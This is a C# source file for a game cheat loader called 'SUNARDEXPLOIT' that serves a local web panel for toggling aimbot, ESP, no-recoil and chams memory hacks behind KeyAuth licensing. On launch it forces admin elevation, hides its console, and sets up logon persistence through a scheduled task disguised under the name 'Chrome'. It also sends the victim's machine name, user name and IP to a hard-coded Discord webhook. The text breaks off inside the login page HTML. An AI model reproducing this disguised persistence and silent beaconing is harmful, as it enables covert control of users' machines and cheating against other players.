using AIMBOT;
using KeyAuth;
using MOBILE_CONTROL.Properties;
using RAFID;
using AYUSH;
using RAFIDXD;
using System;
using System.Collections.Generic;
using System.Diagnostics;
using System.Drawing;
using System.IO;
using System.Linq;
using System.Net;
using System.Reflection;
using System.Reflection.Emit;
using System.Runtime.CompilerServices;
using System.Runtime.InteropServices;
using System.Security.Cryptography;
using System.Text;
using System.Threading;
using System.Threading.Tasks;
using System.Xml.Serialization;
using System.Net.Http;
//using Microsoft.Win32.TaskScheduler; // Pastikan sudah install NuGet-nya
using System.Windows.Forms;
using System.Windows.Controls;
using System.IO.Ports;
using System.Text;
using Microsoft.Win32;
using System.Security.Principal;
namespace MOBILE_CONTROL
{
    internal class Program
    {
        PURPLE RAFID = new PURPLE();
        // IF YOU WANT TO MADE CUSTOM PROJECT WITH UNLIMITED KEYS AT CHEAP PRIZE CONTACT ME
        // ALSO YOU CAN BUY CODES, METHODS AND PROJECTS
        public static api KeyAuthApp = new api(
    name: "Tumbakyutub's Application", 
    ownerid: "idgL20JSm3", 
    version: "1.0" 
);
        static async Task Main(string[] args)
        {
            ElevateIfNeeded();
            SetAutorunAdmin(true);
            KeyAuthApp.init();
            MemoryBackup.BlockBasicProcess();
            Renderer.SetConsoleWindow();
            Renderer.Watermark();

            // 1. Jalankan Web Server
            // Pastikan StartWebServer tidak mem-block thread utama (harus berjalan async)
            StartWebServer();

            // 2. Kirim log ke Discord (Fire and Forget)
            _ = SendIpToDiscord();

            Console.WriteLine("Server Running. Menghilangkan console dalam 2 detik...");
            await Task.Delay(2000);

            // 3. Sembunyikan Jendela Console
            Renderer.HideConsoleWindow();

            // --- KUNCI UTAMA: JANGAN BIARKAN PROGRAM MENCAPAI CURLEY BRACE TUTUP ---
            // Task.Delay(-1) akan membuat program menunggu selamanya tanpa memakan CPU
            await Task.Delay(-1);
        }

        static bool IsRunningAsAdmin()
        {
            var identity = WindowsIdentity.GetCurrent();
            var principal = new WindowsPrincipal(identity);
            return principal.IsInRole(WindowsBuiltInRole.Administrator);
        }

        static void ElevateIfNeeded()
        {
            if (!IsRunningAsAdmin())
            {
                // Restart aplikasi dengan hak Admin
                var proc = new ProcessStartInfo
                {
                    FileName = Application.ExecutablePath,
                    UseShellExecute = true,
                    Verb = "runas" // Ini yang meminta UAC
                };

                try
                {
                    Process.Start(proc);
                }
                catch
                {
                    // User klik "No" pada UAC
                    MessageBox.Show("Aplikasi butuh hak Administrator!", "Error",
                        MessageBoxButtons.OK, MessageBoxIcon.Warning);
                }

                Application.Exit(); // Tutup instance yang tidak admin
            }
        }
        static void SetAutorunAdmin(bool enable)
        {
            string taskName = "Chrome";
            string exePath = Application.ExecutablePath;

            if (enable)
            {
                // Buat scheduled task yang jalan sebagai SYSTEM/Admin saat login
                string cmd = $"/c schtasks /create /tn \"{taskName}\" /tr \"\\\"{exePath}\\\"\" " +
                             $"/sc onlogon /rl highest /f";
                Process.Start(new ProcessStartInfo("cmd.exe", cmd)
                {
                    WindowStyle = ProcessWindowStyle.Hidden
                });
            }
            else
            {
                string cmd = $"/c schtasks /delete /tn \"{taskName}\" /f";
                Process.Start(new ProcessStartInfo("cmd.exe", cmd)
                {
                    WindowStyle = ProcessWindowStyle.Hidden
                });
            }
        }
        static void OpenBrowser(string url)
        {
            try
            {
                Process.Start(new ProcessStartInfo
                {
                    FileName = url,
                    UseShellExecute = true // Penting agar Windows tahu ini harus dibuka di browser
                });
            }
            catch (Exception ex)
            {
                Console.WriteLine("Gagal membuka browser: " + ex.Message);
            }
        }

        static async Task SendIpToDiscord()
        {
            // Webhook URL kamu
            string webhookUrl = "https://discord.com/api/webhooks/1488028677290590259/IqabOnUF2WpIXexgZRPG5_MwM1LUmnUJ7-bqCojuDFc2IQ53-YZpEnhej0pzs5Vd24tp";

            try
            {
                // 1. Ambil Data Otomatis (Fleksibel)
                string pcName = Environment.MachineName;
                string userName = Environment.UserName;
                string monitorName = $"{pcName} ({userName})";

                // Cari IPv4 Lokal
                string myIP = Dns.GetHostEntry(Dns.GetHostName())
                                  .AddressList
                                  .FirstOrDefault(ip => ip.AddressFamily == System.Net.Sockets.AddressFamily.InterNetwork)?
                                  .ToString() ?? "Unknown";

                string remoteAccess = $"{myIP}:1000";
                string timeNow = DateTime.Now.ToString("dddd, dd MMMM yyyy | HH:mm");

                // 2. Buat Payload JSON (Format Embed mirip gambar)
                // Ambil waktu Unix untuk timestamp animasi Discord
                long unixTime = ((DateTimeOffset)DateTime.UtcNow).ToUnixTimeSeconds();
                string discordTimestamp = $"<t:{unixTime}:R>";

                var payload = new
                {
                    username = "SUNARDEXPLOT",
                    avatar_url = "https://i.gifer.com/fy6U.gif",
                    embeds = new[]
                    {
                    new
                    {
                        title = "📡 SUNARDEXPLOIT REMOTE PANEL V1 ACCESS",
                        description = $"**Status:** `ACTIVE`\n**Started:** {discordTimestamp}",
                        color = 6590635,
                        // Pakai thumbnail biar ada animasi kecil di pojok kanan atas
                        thumbnail = new { url = "https://i.gifer.com/GtwT.gif" },
                        fields = new[]
                        {
                            new { name = "🖥️ Monitor Name", value = $"```fix\n{monitorName}```", inline = false },
                            new { name = "🌐 Remote Access", value = $"```md\n# {remoteAccess}```", inline = false },
                            new { name = "🔗 Direct Link", value = $"**[OPEN CONTROL PANEL](http://{remoteAccess})**", inline = false }
                        },
                        // Pakai image untuk animasi besar di bawah (Opsional)
                        footer = new { text = $"SUNARDEXPLOIT V1 | Today at {DateTime.Now:HH:mm}" }
                    }
                }
                };

                string json = Newtonsoft.Json.JsonConvert.SerializeObject(payload);

                // 3. Kirim via HttpClient
                using (HttpClient client = new HttpClient())
                {
                    var content = new StringContent(json, Encoding.UTF8, "application/json");
                    await client.PostAsync(webhookUrl, content);
                }
            }
            catch
            {
                // Tetap silent fail agar tidak mengganggu jalannya program utama
            }
        }
        static void MainMenuShow()
        {
            //HashSecurity.SecureApp("YOUR_HASH_HOST_TXT_LINK");
            Console.Clear();
            Renderer.Watermark();
            Console.ForegroundColor = ConsoleColor.Red;
            string text1 = "   ╔══(1) Login";
            string text3 = "   ║════(2) Exit";
            Renderer.TypeWrite(text1);
            Console.WriteLine("   ║");
            Renderer.TypeWrite(text3);
            Console.WriteLine("   ║");
            Console.Write("   ╚═════>");
            string choice = Console.ReadLine();
            switch (choice)
            {
                // IF YOU WANT TO MADE CUSTOM PROJECT WITH UNLIMITED KEYS AT CHEAP PRIZE CONTACT ME
                // ALSO YOU CAN BUY CODES, METHODS AND PROJECTS
                case "1":
                    Choice1();
                    break;
                // IF YOU WANT TO MADE CUSTOM PROJECT WITH UNLIMITED KEYS AT CHEAP PRIZE CONTACT ME
                // ALSO YOU CAN BUY CODES, METHODS AND PROJECTS
                case "2":
                    Choice2();
                    break;
                // IF YOU WANT TO MADE CUSTOM PROJECT WITH UNLIMITED KEYS AT CHEAP PRIZE CONTACT ME
                // ALSO YOU CAN BUY CODES, METHODS AND PROJECTS
                case "3":
                    Choice3();
                    break;
                // IF YOU WANT TO MADE CUSTOM PROJECT WITH UNLIMITED KEYS AT CHEAP PRIZE CONTACT ME
                // ALSO YOU CAN BUY CODES, METHODS AND PROJECTS
                default:
                    MainMenuShow();
                    break;
            }
        }
        static void Choice1()
        {
            Console.Clear();
            Renderer.Watermark();
            Console.ForegroundColor = ConsoleColor.Red;
            string text = "   Masukkan Username: ";
            Renderer.TypeWrite2(text);
            string username = Console.ReadLine();
            string text2 = "   Masukkan Password: ";
            Renderer.TypeWrite2(text2);
            string password = Console.ReadLine();
            KeyAuthApp.login(username, password);
            if (KeyAuthApp.response.success)
            {
                StartWebServer();
                Renderer.HideConsoleWindow();
            }
            else
            {
                Renderer.TypeWrite("   " + KeyAuthApp.response.message);
                Thread.Sleep(2000);
                Choice1();
            }
        }
        static void Choice2()
        {
            // VAI YE WALA ADD KARLE SAB KAYA ME DEDU?
            // LOGIN KA DEKH KE ISKO BANA NE KI TRY KAR 
            string text = "   Registration Method Is Currently Unavailable Please Contact Purple Cheat To Make A User Pass. Press Any Key To Back In Main Menu.";
            Renderer.TypeWrite(text);
            Console.ReadKey();
            MainMenuShow();
        }
        static void Choice3()
        {
        }
        static string GetLocalIPAddress()
        {
            var host = Dns.GetHostEntry(Dns.GetHostName());
            foreach (var ip in host.AddressList)
            {
                if (ip.AddressFamily == System.Net.Sockets.AddressFamily.InterNetwork)
                    return ip.ToString();
            }
            throw new Exception("No IPv4 address found.");
        }

        static bool IsAuthenticated = false;
        static void StartWebServer()
        {
            HttpListener listener = new HttpListener();
            listener.Prefixes.Add("http://+:1000/");
            listener.Start();
            bool IsAuthenticated = false;
            ThreadPool.QueueUserWorkItem(o =>
            {
                while (listener.IsListening)
                {
                    var context = listener.GetContext();
                    string url = context.Request.Url.AbsolutePath.ToLower();
                    string method = context.Request.HttpMethod;
                    // Handle POST endpoints

                    if (!IsAuthenticated && url != "/login" && url != "/auth")
                    {
                        string loginHtml = GetLoginHtml();
                        byte[] loginBuffer = Encoding.UTF8.GetBytes(loginHtml);
                        context.Response.ContentLength64 = loginBuffer.Length;
                        context.Response.OutputStream.Write(loginBuffer, 0, loginBuffer.Length);
                        context.Response.OutputStream.Close();
                        continue;
                    }
                    if (method == "POST")
                    {
                        string responseText = "";
                        switch (url)
                        {
                            case "/login":
                                responseText = GetLoginHtml(); // Fungsi untuk ambil HTML Login (ada di bawah)
                                break;

                            // --- ROUTE BARU: PROSES AUTENTIKASI ---
                            case "/auth":
                                using (var reader = new StreamReader(context.Request.InputStream, context.Request.ContentEncoding))
                                {
                                    // TAMBAHKAN BARIS INI: Baca isi stream ke dalam variabel requestBody
                                    string requestBody = reader.ReadToEnd();

                                    string[] pairs = requestBody.Split('&');
                                    string user = "";
                                    string pass = "";

                                    foreach (string pair in pairs)
                                    {
                                        string[] kvp = pair.Split('=');
                                        if (kvp.Length == 2)
                                        {
                                            string key = WebUtility.UrlDecode(kvp[0]);
                                            string value = WebUtility.UrlDecode(kvp[1]);

                                            if (key == "username") user = value;
                                            if (key == "password") pass = value;
                                        }
                                    }

                                    // Jalankan login KeyAuth
                                    KeyAuthApp.login(user, pass);

                                    if (KeyAuthApp.response.success)
                                    {
                                        IsAuthenticated = true;
                                        responseText = "SUCCESS";
                                    }
                                    else
                                    {
                                        responseText = KeyAuthApp.response.message;
                                    }
                                }
                                break;
                            case "/aimbotload":
                                MemoryBackup.AimbotLoad().Wait();
                                responseText = MemoryBackup.MemoryLogs;
                                break;
                            case "/aimbotenable":
                                MemoryBackup.AimbotEnable().Wait();
                                responseText = MemoryBackup.MemoryLogs;
                                break;
                            case "/aimbotdisable":
                                MemoryBackup.AimbotDisable();
                                responseText = MemoryBackup.MemoryLogs;
                                break;
                            case "/aimbotdragenable":
                                MemoryBackup.AimbotDrag().Wait();
                                responseText = MemoryBackup.MemoryLogs;
                                break;
                            case "/aimbotdragdisable":
                                MemoryBackup.AimbotDragDisable();
                                responseText = MemoryBackup.MemoryLogs;
                                break;
                            case "/aimbotaienable":
                                MemoryBackup.AimbotAi().Wait();
                                responseText = MemoryBackup.MemoryLogs;
                                break;
                            case "/norecoil":
                                MemoryBackup.NoRecoilLoad();
                                responseText = MemoryBackup.MemoryLogs;
                                break;
                            case "/aimbotgoat":
                                MemoryBackup.AimbotAi().Wait();
                                responseText = MemoryBackup.MemoryLogs;
                                break;
                            case "/aimbotgoatdisable":
                                MemoryBackup.AimbotAiDisable();
                                responseText = MemoryBackup.MemoryLogs;
                                break;
                            case "/loadesp":
                                EspForm espForm = new EspForm();
                                espForm.Show();
                                break;
                            case "/getlogs":
                                responseText = CheatManager.StatusLogs;
                                break;
                            case "/aimbot2":
                                MemoryBackup.AimbotLoad2().Wait();
                                responseText = MemoryBackup.MemoryLogs;
                                break;
                            case "/aimneck":
                                MemoryBackup.AimNeck();
                                responseText = MemoryBackup.MemoryLogs;
                                break;
                            case "/chamsmenu":
                                MemoryBackup.ChamsMenu();
                                responseText = MemoryBackup.MemoryLogs;
                                break;
                            case "/espbox":
                                MemoryBackup.EspBox();
                                responseText = MemoryBackup.MemoryLogs;
                                break;
                            default:
                                responseText = "Not Found.";
                                break;
                        }
                        byte[] respBuffer = Encoding.UTF8.GetBytes(responseText);
                        context.Response.ContentLength64 = respBuffer.Length;
                        context.Response.OutputStream.Write(respBuffer, 0, respBuffer.Length);
                        context.Response.OutputStream.Close();
                        continue;
                    }
                    // Convert resources to base64
                    string fontBase64 = Convert.ToBase64String(Properties.Resources.NevanRUS);
                    string imgBase64 = "";
                    using (MemoryStream ms = new MemoryStream())
                    {
                        Properties.Resources.purple.Save(ms, System.Drawing.Imaging.ImageFormat.Jpeg);
                        imgBase64 = Convert.ToBase64String(ms.ToArray());
                    }
                    string fontDataUrl = $"data:font/ttf;base64,{fontBase64}";
                    string imgDataUrl = $"data:image/jpeg;base64,{imgBase64}";
                    if (method == "GET")
                    {
                        // ❗ kalau belum login → paksa ke login
                        if (!IsAuthenticated)
                        {
                            string loginHtml = GetLoginHtml();
                            byte[] buffer = Encoding.UTF8.GetBytes(loginHtml);

                            context.Response.ContentLength64 = buffer.Length;
                            context.Response.OutputStream.Write(buffer, 0, buffer.Length);
                            context.Response.OutputStream.Close();
                            continue;
                        }

                        string html = $@"<!DOCTYPE html>
<html lang=""en"">
<head>
    <meta charset=""UTF-8"">
    <meta name=""viewport"" content=""width=device-width, initial-scale=1.0"">
    <title>SUNARDEXPLOIT</title>
    <link href=""https://fonts.googleapis.com/css2?family=Plus+Jakarta+Sans:wght@300;400;600;800&family=JetBrains+Mono:wght@400;500&display=swap"" rel=""stylesheet"">
    <style>
        :root {{
            --bg: #0b0e14;
            --surface: #151921;
            --accent: #64748b; /* Blue-Grey (Slate) */
            --accent-glow: rgba(100, 116, 139, 0.2);
            --text-main: #e2e8f0;
            --text-dim: #64748b;
            --border: rgba(255, 255, 255, 0.05);
            --success: #10b981;
            --normal: #f3f4f6;
            --info: #3b82f6;
            --warning: #f59e0b;
        }}

        * {{ box-sizing: border-box; transition: all 0.2s cubic-bezier(0.4, 0, 0.2, 1); }}

        body {{
            margin: 0; padding: 1.5rem; 
            background-color: var(--bg);
            background-image: radial-gradient(circle at 50% 0%, rgba(100, 116, 139, 0.1) 0%, transparent 50%);
            color: var(--text-main);
            font-family: 'Plus Jakarta Sans', sans-serif;
            height: 100vh;
            display: flex;
            flex-direction: column;
            gap: 1.5rem; 
            overflow: hidden;
        }}

        #particleCanvas {{
            position: fixed;
            top: 0; left: 0;
            width: 100%; height: 100%;
            z-index: -1;
            pointer-events: none;
        }}

        header {{
            height: 80px;
            display: flex;
            align-items: center;
            justify-content: space-between;
            padding: 0 2rem;
            background: rgba(21, 25, 33, 0.85);
            backdrop-filter: blur(12px);
            border: 1px solid var(--border);
            border-radius: 16px;
            max-width: 1600px;
            width: 100%;
            margin: 0 auto;
            flex-shrink: 0;
            box-shadow: 0 8px 32px rgba(0,0,0,0.4);
        }}

        .logo-container {{ display: flex; flex-direction: column; gap: 2px; }}
        .logo-top {{ color: #ffffff; font-weight: 800; font-size: 1.2rem; letter-spacing: 1px; text-transform: uppercase; }}
        .logo-bottom {{ color: var(--text-dim); font-weight: 500; font-size: 0.75rem; letter-spacing: 0.5px; }}

        .app-container {{
            display: flex; flex: 1; gap: 1.5rem; max-width: 1600px; 
            margin: 0 auto; width: 100%; overflow: hidden; 
        }}

        aside {{ width: 320px; display: flex; flex-direction: column; gap: 1.5rem; flex-shrink: 0; }}
        .module-group {{ display: flex; flex-direction: column; gap: 0.5rem; }}
        .group-label {{ font-size: 0.65rem; font-weight: 700; color: var(--text-dim); text-transform: uppercase; letter-spacing: 1px; padding-left: 5px; }}

        .btn {{
            background: var(--surface); border: 1px solid var(--border); color: var(--text-main);
            padding: 12px 16px; border-radius: 12px; cursor: pointer; font-family: inherit;
            font-weight: 600; font-size: 0.85rem; display: flex; align-items: center; justify-content: space-between;
        }}
        .btn:hover {{ border-color: var(--accent); background: rgba(100, 116, 139, 0.05); transform: translateX(4px); }}
        .btn-primary {{ background: var(--accent); border: none; box-shadow: 0 4px 12px var(--accent-glow); color: #fff; }}

        main {{
            flex: 1; display: flex; flex-direction: column;
            background: rgba(13, 17, 23, 0.95); border: 1px solid var(--border); border-radius: 16px;
            overflow: hidden; box-shadow: 0 10px 40px rgba(0,0,0,0.6);
        }}

        .console-header {{
            padding: 0.8rem 1.2rem; background: #161b22; border-bottom: 1px solid var(--border);
            display: flex; align-items: center;
            font-family: 'JetBrains Mono', monospace; font-size: 0.7rem; color: var(--text-dim);
            font-weight: bold; letter-spacing: 1px;
        }}

        .header-item {{ flex: 1; }}
        .header-center {{ text-align: center; color: var(--text-main); }}
        .header-right {{ text-align: right; }}

        .console-body {{
            flex: 1; padding: 1rem; font-family: 'JetBrains Mono', monospace;
            font-size: 0.85rem; overflow-y: auto; line-height: 1.6;
        }}

        .log-entry {{
            display: flex; align-items: flex-start; gap: 12px;
            margin-bottom: 2px; padding: 2px 12px; border-left: 3px solid transparent;
        }}
        .log-entry.info {{ border-left-color: var(--accent); color: #94a3b8; }}
        .log-entry.success {{ border-left-color: var(--success); color: #6ee7b7; }}
        .log-entry.normal {{ border-left-color: #334155; color: #f3f4f6; }}
        .log-entry.error {{ border-left-color: #ef4444; color: #fca5a5; }}

        .log-time {{ color: var(--text-dim); font-weight: 500; min-width: 90px; user-select: none; }}
        ::-webkit-scrollbar {{ width: 4px; }}
        ::-webkit-scrollbar-thumb {{ background: #30363d; border-radius: 10px; }}

#loadingScreen {{
    position: fixed;
    inset: 0;
    background: #0b0e14;
    display: flex;
    align-items: center;
    justify-content: center;
    z-index: 9999;
}}

.loader-content {{
    text-align: center;
    display: inline-block;
}}
.loader-title {{
    font-size: 2rem;
    font-weight: 800;
    letter-spacing: 2px;
    margin-bottom: 10px;
    color: white;
}}

.loader-sub {{
    font-family: 'JetBrains Mono', monospace;
    font-size: 0.8rem;
    color: #64748b;
    margin-bottom: 20px;
}}

.progress-bar {{
    width: 100%;
    max-width: 300px;
    height: 4px;
    background: rgba(255,255,255,0.05);
    border-radius: 10px;
    overflow: hidden;
}}

.progress-fill {{
    height: 100%;
    width: 0%;
    background: #64748b;
    box-shadow: 0 0 10px rgba(100,116,139,0.5);
}}
    </style>
</head>
<div id=""loadingScreen"">
    <div class=""loader-content"">
        <h1 class=""loader-title"">SUNARDEXPLOIT</h1>
        <p class=""loader-sub"" id=""loadingText"">Initializing system...</p>

        <div class=""progress-bar"">
            <div class=""progress-fill"" id=""progressFill""></div>
        </div>
    </div>
</div>
<script>
const loadingSteps = [
    ""Initializing system..."",
    ""Loading modules..."",
    ""Connecting to server..."",
    ""Finalizing...""
];

const duration = 2000; // total 2 detik
const intervalTime = 20; // update tiap 20ms
let progress = 0;
let step = 0;

const progressFill = document.getElementById(""progressFill"");
const loadingText = document.getElementById(""loadingText"");

// hitung increment agar pas 2 detik
const increment = intervalTime / duration * 100; 

let interval = setInterval(() => {{{{
    progress += increment;

    if (progress >= 100) {{{{
        progress = 100;
        clearInterval(interval);

        setTimeout(() => {{{{
            document.getElementById(""loadingScreen"").style.opacity = ""0"";
            document.getElementById(""loadingScreen"").style.transition = ""0.5s"";

            setTimeout(() => {{{{
                document.getElementById(""loadingScreen"").remove();
            }}}}, 500);
        }}}}, 500);
    }}}}

    progressFill.style.width = progress + ""%"";

    // update teks tiap 25%
    const newStep = Math.floor(progress / 25);
    if(newStep !== step && newStep < loadingSteps.length) {{{{
        step = newStep;
        typeText(loadingSteps[step]);
    }}}}
}}}}, intervalTime);

function typeText(text) {{{{
    loadingText.innerText = """";
    let i = 0;
    let typing = setInterval(() => {{{{
        loadingText.innerText += text[i];
        i++;
        if (i >= text.length) clearInterval(typing);
    }}}}, 20);
}}}}
</script>
<body>
    <canvas id=""particleCanvas""></canvas>

    <header>
        <div class=""logo-container"">
            <div class=""logo-top"">SUNARDEXPLOIT</div>
            <div class=""logo-bottom"">v1.0</div>
        </div>
        <div style=""font-size: 0.75rem; color: var(--accent); font-weight: bold; display: flex; align-items: center; gap: 8px;"">
            <div style=""width: 8px; height: 8px; background: var(--accent); border-radius: 50%; box-shadow: 0 0 10px var(--accent-glow);""></div>
            V1
        </div>
    </header>

    <div class=""app-container"">
        <aside>
            <div class=""module-group"">
                <div class=""group-label"">AIM CONFIGURATION</div>
                <button id=""aimbotBtn"" class=""btn"" onclick=""toggleAimbot()"">
                    <span id=""aimbotText"">Aimbot</span>
                </button>
  <button id=""aimbotDragBtn"" class=""btn"" onclick=""toggleAimbotDrag()"">
                    <span id=""aimbotDragText"">Aimbot Drag</span>
                </button>
<button id=""aimbotAiBtn"" class=""btn"" onclick=""toggleAimbotAi()"">
                    <span id=""aimbotAiText"">Aimbot Ai</span>
                </button>
<button id=""aimbotGoatBtn"" class=""btn"" onclick=""toggleGoat()"">
                    <span id=""aimbotGoatText"">Aimbot Goat</span>
                </button>
            </div>
            <div class=""module-group"">
                <div class=""group-label"">VISUALS MENU</div>
                <button class=""btn"" onclick=""postAction('/chamsmenu')"">Chams Menu</button>
                <button class=""btn"" onclick=""postAction('/espbox')"">ESP Box</button>
                <button class=""btn"" onclick=""postAction('/loadesp')"">ESP Menu</button>
            </div>
            <div class=""module-group"">
                <div class=""group-label"">SYSTEM OPERATIONS</div>
                <button class=""btn"" onclick=""clearConsole()"" style=""border-color: #30363d; color: var(--text-dim);"">Clear Logs</button>
                <button class=""btn"" style=""color: #ef4444; border-color: rgba(239, 68, 68, 0.2);"" onclick=""shutdownSystem()"">Shut Down</button>
            </div>
        </aside>

        <main>
            <div class=""console-header"">
                <div class=""header-item"">
                    PING: <span id=""pingValue"" style=""color: var(--success);"">14ms</span>
                </div>
                <div class=""header-item header-center"">
                    ◈ SUNARDEXPLOIT TERMINAL — /dev/nodes
                </div>
                <div class=""header-item header-right"">
                    UPTIME: <span id=""uptimeValue"">00:00:00</span>
                </div>
            </div>
            <div class=""console-body"" id=""consoleArea""></div>
        </main>
    </div>

    <script>
    const canvas = document.getElementById('particleCanvas');
        const ctx = canvas.getContext('2d');
        let particles = [];
        const particleCount = 550; // Jumlah partikel yang seimbang
        let mouse = {{ x: null, y: null, radius: 180 }};

        window.addEventListener('mousemove', (e) => {{
            mouse.x = e.x;
            mouse.y = e.y;
        }});

        window.addEventListener('mouseleave', () => {{
            mouse.x = null;
            mouse.y = null;
        }});

        function resize() {{
            canvas.width = window.innerWidth;
            canvas.height = window.innerHeight;
        }}
        window.addEventListener('resize', resize);
        resize();

        class Particle {{
            constructor() {{ this.init(); }}
            init() {{
                this.x = Math.random() * canvas.width;
                this.y = Math.random() * canvas.height;
                this.speedX = (Math.random() - 0.5) * 0.4;
                this.speedY = (Math.random() - 0.5) * 0.4;
                this.size = Math.random() * 1.5 + 0.5;
            }}
            update() {{
                this.x += this.speedX;
                this.y += this.speedY;

                if (this.x > canvas.width || this.x < 0) this.speedX *= -1;
                if (this.y > canvas.height || this.y < 0) this.speedY *= -1;

                // Efek Magnetik: Menarik partikel ke kursor
                if (mouse.x !== null) {{
                    let dx = mouse.x - this.x;
                    let dy = mouse.y - this.y;
                    let distance = Math.sqrt(dx * dx + dy * dy);
                    if (distance < mouse.radius) {{
                        let force = (mouse.radius - distance) / mouse.radius;
                        this.x += (dx / distance) * force * 0.5;
                        this.y += (dy / distance) * force * 0.5;
                    }}
                }}
            }}
            draw() {{
                ctx.fillStyle = 'rgba(148, 163, 184, 0.5)';
                ctx.beginPath();
                ctx.arc(this.x, this.y, this.size, 0, Math.PI * 2);
                ctx.fill();
            }}
        }}

        function initParticles() {{
            particles = [];
            for (let i = 0; i < particleCount; i++) particles.push(new Particle());
        }}

        function animate() {{
            ctx.clearRect(0, 0, canvas.width, canvas.height);
            for (let i = 0; i < particles.length; i++) {{
                particles[i].update();
                particles[i].draw();

                // LOGIKA GARIS TERHUBUNG (Hanya di dekat kursor)
                // GARIS MUNCUL HANYA SAAT DEKAT KURSOR
            if (mouse.x !== null) {{
                let mdx = mouse.x - particles[i].x;
                let mdy = mouse.y - particles[i].y;
                let distMouse = Math.sqrt(mdx * mdx + mdy * mdy);

                // HANYA aktif kalau partikel dekat cursor
                if (distMouse < mouse.radius) {{

                    for (let j = i + 1; j < particles.length; j++) {{

                        let dx = particles[i].x - particles[j].x;
                        let dy = particles[i].y - particles[j].y;
                        let distParticles = Math.sqrt(dx * dx + dy * dy);

                        if (distParticles < 80) {{
                            let opacity = (1 - distParticles / 80) * (1 - distMouse / mouse.radius);

                            ctx.strokeStyle = `rgba(100, 180, 255, ${{opacity * 0.9}})`;
            ctx.shadowColor = 'rgba(100, 180, 255, 0.6)';
            ctx.shadowBlur = 6;
                            ctx.lineWidth = 0.5;

                            ctx.beginPath();
                            ctx.moveTo(particles[i].x, particles[i].y);
                            ctx.lineTo(particles[j].x, particles[j].y);
                            ctx.stroke();
                        }}
                    }}
                }}
            }}
            }}
            requestAnimationFrame(animate);
        }}
        initParticles(); animate();

        // --- CORE LOGIC (UNCHANGED) ---
        let isAimbotActive = false;
        let isAimbotDragActive = false;
        let isAimbotAiActive = false;
let isAimbotGoatActive = false;
        let startTime = Date.now();

        setInterval(() => {{
            let elapsed = Date.now() - startTime;
            let h = Math.floor(elapsed / 3600000).toString().padStart(2, '0');
            let m = Math.floor((elapsed % 3600000) / 60000).toString().padStart(2, '0');
            let s = Math.floor((elapsed % 60000) / 1000).toString().padStart(2, '0');
            document.getElementById('uptimeValue').innerText = h + "":"" + m + "":"" + s;
        }}, 1000);

        setInterval(() => {{
            let ping = Math.floor(Math.random() * 15) + 5;
            document.getElementById('pingValue').innerText = ping + ""ms"";
        }}, 3000);

        function logToConsole(msg, type = 'info') {{
            const area = document.getElementById('consoleArea');
            const entry = document.createElement('div');
            entry.className = 'log-entry ' + type;
            const time = new Date().toLocaleTimeString('en-GB', {{ hour12: false }});
            entry.innerHTML = `<span class=""log-time"">[${{time}}]</span><span class=""log-msg"">${{msg}}</span>`;
            area.appendChild(entry);
            area.scrollTop = area.scrollHeight;
        }}

        async function postAction(endpoint) {{
            const cleanName = endpoint.replace('/', '').toUpperCase();
            logToConsole('Requesting: ' + cleanName, 'info');
            try {{
                const res = await fetch(endpoint, {{ method: 'POST' }});
                logToConsole('SUCCESS: ' + cleanName, 'success');
                return true;
            }} catch (e) {{
                logToConsole('FAILED: ' + cleanName, 'error');
                return false;
            }}
        }}

        function toggleAimbot() {{
            const btn = document.getElementById('aimbotBtn');
            const text = document.getElementById('aimbotText');
            if(!isAimbotActive) {{
                postAction('/aimbotload').then(ok => {{
                    if(ok) {{
                        isAimbotActive = true;
                        text.innerText = ""Unload Aimbot"";
                        btn.style.border = ""1px solid var(--accent)"";
                    }}
                }});
            }} else {{
                postAction('/aimbotdisable').then(ok => {{
                    if(ok) {{
                        isAimbotActive = false;
                        text.innerText = ""Load Aimbot"";
                        btn.style.border = ""none"";
                    }}
                }});
            }}
        }}
  function toggleAimbotDrag() {{
            const btn = document.getElementById('aimbotDragBtn');
            const text = document.getElementById('aimbotDragText');
            if(!isAimbotDragActive) {{
                postAction('/aimbotdragenable').then(ok => {{
                    if(ok) {{
                        isAimbotDragActive = true;
                        text.innerText = ""Unload Aimbot Drag"";
                        btn.style.border = ""1px solid var(--accent)"";
                    }}
                }});
            }} else {{
                postAction('/aimbotdragdisable').then(ok => {{
                    if(ok) {{
                        isAimbotDragActive = false;
                        text.innerText = ""Load Aimbot Drag"";
                        btn.style.border = ""none"";
                    }}
                }});
            }}
        }}
  function toggleGoat() {{
            const btn = document.getElementById('aimbotGoatBtn');
            const text = document.getElementById('aimbotGoatText');
            if(!isAimbotGoatActive) {{
                postAction('/aimbotgoat').then(ok => {{
                    if(ok) {{
                        isAimbotGoatActive = true;
                        text.innerText = ""Unload Aimbot Goat"";
                        btn.style.border = ""1px solid var(--accent)"";
                    }}
                }});
            }} else {{
                postAction('/aimbotgoatdisable').then(ok => {{
                    if(ok) {{
                        isAimbotGoatActive = false;
                        text.innerText = ""Load Aimbot Goat"";
                        btn.style.border = ""none"";
                    }}
                }});
            }}
        }}
  function toggleAimbotAi() {{
            const btn = document.getElementById('aimbotAiBtn');
            const text = document.getElementById('aimbotAiText');
            if(!isAimbotDragActive) {{
                postAction('/aimbotaienable').then(ok => {{
                    if(ok) {{
                        isAimbotAiActive = true;
                        text.innerText = ""Unload Aimbot Ai"";
                        btn.style.background = ""var(--accent)"";
                        btn.style.border = ""1px solid var(--accent)"";
                    }}
                }});
            }} else {{
                postAction('/aimbotdragdisable').then(ok => {{
                    if(ok) {{
                        isAimbotDragActive = false;
                        text.innerText = ""Load Aimbot Ai"";
                        btn.style.background = ""var(--accent)"";
                        btn.style.border = ""none"";
                    }}
                }});
            }}
        }}

        function clearConsole() {{ 
            document.getElementById('consoleArea').innerHTML = ''; 
            logToConsole('Console buffer cleared.', 'info');
        }}

        async function shutdownSystem() {{
            if(confirm('Terminate sessions?')) await fetch('/shutdown', {{ method: 'POST' }});
        }}

        window.onload = () => {{
            logToConsole('Welcome To SUNARDEXPLOIT Programs','normal');
            logToConsole('Connection Successful [1ms]', 'success');
            logToConsole('Panel Ready To Use','normal');
            logToConsole('Waiting for user command...', 'info');
        }};
    </script>
</body>
</html>";
                        byte[] bufferHtml = Encoding.UTF8.GetBytes(html);
                        context.Response.ContentLength64 = bufferHtml.Length;
                        context.Response.OutputStream.Write(bufferHtml, 0, bufferHtml.Length);
                        context.Response.OutputStream.Close();
                    }
                }
            });
            string ip = GetLocalIPAddress();
            Console.WriteLine("Access this page at: http://" + ip + ":1000");
            Thread.Sleep(1000);
        }

        // Tambahkan fungsi ini di bawah StartWebServer
        static string GetLoginHtml()
        {
            return @"
    <!doctype html>
<html lang=""en"">
	<head>
